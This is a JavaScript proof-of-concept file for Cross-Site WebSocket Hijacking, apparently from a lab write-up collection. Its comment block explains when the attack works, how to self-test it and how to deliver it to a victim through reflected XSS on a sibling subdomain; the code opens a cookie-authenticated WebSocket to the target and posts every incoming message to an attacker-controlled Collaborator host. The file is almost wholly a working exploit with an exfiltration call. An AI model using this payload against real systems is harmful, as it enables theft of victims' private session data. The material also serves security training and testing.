/*
 * Cross-Site WebSocket Hijacking (CSWSH) PoC.
 *
 * Use when a WebSocket handshake is authenticated purely by cookies (no
 * separate token/origin check), and you have a way to run this script from
 * a same-site (or same-origin) context that carries the victim's session
 * cookie — e.g. a sibling subdomain with its own XSS bug, bypassing a
 * SameSite=Strict cookie on the main domain.
 *
 * See: writeups/csrf/09-samesite-strict-sibling-domain-cswsh.md
 *
 * Self-test first: run this directly in the DevTools console of a page
 * served from the ATTACKER-CONTROLLED origin you plan to deliver from
 * (e.g. the sibling subdomain), logged in as yourself, and confirm your
 * own Collaborator/listener receives the data. Only then deliver it to
 * a real victim.
 *
 * Delivery pattern used in the lab: embed this (URL-encoded) as a
 * reflected-XSS payload on the sibling domain, e.g. as a `username`
 * parameter value, wrapped in an auto-navigating <script> redirect from
 * the exploit server.
 */

var ws = new WebSocket("wss://TARGET-DOMAIN/chat");

ws.onopen = () => {
  // Adjust this to whatever message the app's chat protocol expects to
  // start receiving history/events.
  ws.send("READY");
};

ws.onmessage = (event) => {
  fetch("https://YOUR-COLLABORATOR-ID.oastify.com", {
    method: "POST",
    mode: "no-cors",
    body: event.data,
  });
};
